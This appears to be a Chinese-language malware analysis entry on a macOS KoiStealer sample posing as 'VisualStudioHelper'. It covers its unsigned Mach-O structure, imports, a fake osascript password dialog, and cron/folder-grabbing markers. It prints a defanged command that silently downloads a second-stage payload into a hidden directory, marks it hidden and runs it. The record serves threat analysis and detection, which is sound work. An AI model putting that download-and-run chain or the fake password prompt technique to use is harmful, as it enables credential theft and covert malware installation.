# [sample] KoiStealer_VisualStudioHelper_adde2970：冒充 VisualStudioHelper 的未签名双架构 Mach-O 窃密器与 osascript 验密弹窗样本

* **攻击类型**：macOS 密码框诱导（Credential Phishing）与信息窃密木马（Infostealer）· 仿冒开发者辅助工具 `VisualStudioHelper` 运行完全未签名的 Universal Fat Mach-O 载荷，通过 `osascript` `display dialog` 弹出本地系统密码框并结合 `check_valid_pass` 验密逻辑套取管理员开机口令，随后在隐藏目录拉取二阶段载荷并窃取系统、应用与加密货币相关凭据
* **活跃时间与地区**：2024 年至 2025 年活跃（Objective-See 恶意样本归档 `KoiStealer.zip`；随包 `readme.txt` 关联 Palo Alto Networks Unit 42 面向加密货币行业的 macOS 恶意软件分析报告） · 主要针对使用 macOS 的软件开发者及加密货币持有者群体 · 定量指标：本档案为单包实样静态逆向与二进制取证记录（原文未披露全网统一感染量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`KoiStealer`
  * **伪装载体与成员结构**：归档包 `KoiStealer.zip` 解包后仅含两个成员——核心可执行载荷 `KoiStealer/VisualStudioHelper`（仿冒微软 Visual Studio 开发辅助工具）与说明文本 `KoiStealer/readme.txt`（仅 4 行，记录 Unit 42 关联情报链接）
  * **二进制格式与实测签名**：`Mach-O Universal Fat` 双架构二进制（魔数 `cafebabe00000002`，同时包含 `x86_64` 与 `arm64` 架构，实测落盘体积 `5,636,672` 字节，约 `5.4 MB`，`ncmds=29`、`sym_count=250`，保留 Rust 编译特征）；代码签名实测为完全未签名（`signed=false`、`adhoc=false`、`certs=[]`、`entitlements=[]`；注：早期旧归档曾误记体积约 2.8 MB 及存在 Ad-Hoc 标识 `update_agent-902af8874c22a5b7`，均未能在本二进制落盘实测中复现）
  * **远程二阶段取载地址（已 defang）**：二进制明文字符串命中 `hxxps://site[.]com/zsh`
  * **完整 SHA-256**：`adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef`
  * **本地样本总库路径**：
    * 原始归档包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/KoiStealer_adde2970b406_KoiStealer.zip`
    * 核心载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/KoiStealer_adde2970b40634e9.bin`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：开发者工具伪装投递与双架构执行入口

* **行为序列与强迫交互**：
  1. 攻击者将核心窃密载荷命名为 `VisualStudioHelper`，以开发者工具安装或环境辅助组件的名义分发，降低开发人员及终端用户对未知二进制的警觉。
  2. 载荷采用 `Mach-O Universal Fat`（`x86_64` + `arm64`）打包，可同时在 Intel 与 Apple Silicon 架构的 macOS 设备上原生执行；但实测该文件未携带任何苹果开发者签名、公证或 Ad-Hoc 签名证书，在 macOS 上运行时需依赖用户手动允许或脚本管道绕过拦截。
* **真实诱骗原话 / 界面文案**：原文与二进制未披露分发网页的外部下载话术；可执行文件本身直接以 `"VisualStudioHelper"` 伪装开发工具身份。

#### 阶段 2：环境指纹采集与 `osascript` 假系统密码框诱导

* **行为序列与强迫交互**：
  1. 进程启动后，通过导入符号 `_sysctl`、`_sysctlbyname` 与 `_CFTimeZoneCopySystem` 收集宿主机硬件配置与系统时区指纹，并链接 `AppKit`、`IOKit`、`Security`、`DiskArbitration`、`SystemConfiguration` 等系统框架，为伪造原生对话框与后续敏感数据访问做准备。
  2. 随后通过 `_posix_spawnp` 子进程执行链拉起 `osascript`，调用 AppleScript 的 `display dialog` 并读取 `text returned` 字段弹出仿系统授权口吻的密码输入框，同时配合内部符号/标记 `check_valid_pass` 对用户输入密码进行本地校验；若输入为空或校验失败，木马重复诱导直至获取有效开机密码（具体弹窗正文在编译期经加密或符号剥离，未能静态明文直出）。
* **真实诱骗原话 / 界面文案**：二进制静态分析确认存在 `osascript` `display dialog` / `text returned` 调用结构及 `check_valid_pass` 验密逻辑，但 `objc_methods`、`objc_classes` 与用户可见弹窗字符串在编译期已被加密或剥离，未能在二进制中静态直出具体弹窗正文；本样本亦无真机界面实拍截图。

#### 阶段 3：隐藏目录拉取二阶段脚本与持久化 / 信息窃密

* **行为序列与强迫交互**：
  1. 静态行为串实测捕获到隐藏目录下载与执行命令片段：木马切换至 `/Users/$USER/.config`，通过 `curl -O -s hxxps://site[.]com/zsh` 静默下载二阶段载荷 `zsh`，随后执行 `chmod +x zsh` 赋予执行权限，并利用 macOS 文件属性标记命令 `chflags hidden zsh` 将其设为隐藏文件后在本地运行 `./zsh`。
  2. 二进制明文字符串同时包含 `check_cron_asked`、`grab_folder_name` 字段及 `/System/Library/Frameworks/Security.framework/Versions/A/Security` 路径引用，配合 `Security` / `IOKit` / `DiskArbitration` 框架引用与 `cron` 检查逻辑实现环境驻留及目标目录数据收割。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的界面提示（下载、隐藏属性设置与目录遍历均在后台通过静默终端命令与系统 API 执行）。

---

### 真实样本静态逆向与代码对抗特征

* **Mach-O 结构与未签名实测指纹**：
  * 文件头魔数：`cafebabe00000002`（Universal Fat Mach-O，含 `x86_64` 与 `arm64` 两个 slice），总大小 `5,636,672` 字节，`ncmds=29`、`sym_count=250`；签名检查结果 `signed=false`、`adhoc=false`、`certs=[]`、`entitlements=[]`。
  * 符号剥离与字符串加密：`objc_methods`、`objc_classes` 与高价值用户提示字符串表均为空，仅保留 Rust 运行时符号及部分明文逻辑标记。
* **导入符号、链接框架与明文命令锚点**：
  * 子进程与命令执行导入符号：`_posix_spawnp`、`_posix_spawn_file_actions_init`、`_posix_spawn_file_actions_adddup2`、`_posix_spawn_file_actions_destroy`、`_posix_spawnattr_setflags`、`_posix_spawnattr_setpgroup`、`_posix_spawnattr_setsigdefault`。
  * 系统指纹与框架引用：`_sysctl`、`_sysctlbyname`、`_CFTimeZoneCopySystem`；链接 `AppKit`、`IOKit`、`Security`、`DiskArbitration`、`SystemConfiguration`，并显式引用 `/System/Library/Frameworks/Security.framework/Versions/A/Security`。
  * 明文逻辑标记与远程取载链：`osascript`（`display dialog` / `text returned`）、`check_valid_pass`、`check_cron_asked`、`grab_folder_name`，以及静默下载隐藏执行片段：
    ```bash
    /Users/$USER/.config && curl -O -s hxxps://site[.]com/zsh && chmod +x zsh && chflags hidden zsh && ./zsh
    ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Palo Alto Networks Unit 42: macOS Malware Targets Crypto Sector](https://unit42.paloaltonetworks.com/macos-malware-targets-crypto-sector/)（引自归档包内附 `KoiStealer/readme.txt`）
* **真实下载样本**：
  * **样本实体（`KoiStealer` / `VisualStudioHelper`）**（来源：`Objective-See` 归档）：完整 SHA-256 `adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef`
  * **样本总库路径**：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/KoiStealer_adde2970b406_KoiStealer.zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/KoiStealer_adde2970b40634e9.bin`
  * **本地实验解包路径**：[adde2970_VisualStudioHelper](file:///c:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/adde2970b40634e9/inner_extracted/adde2970_VisualStudioHelper)
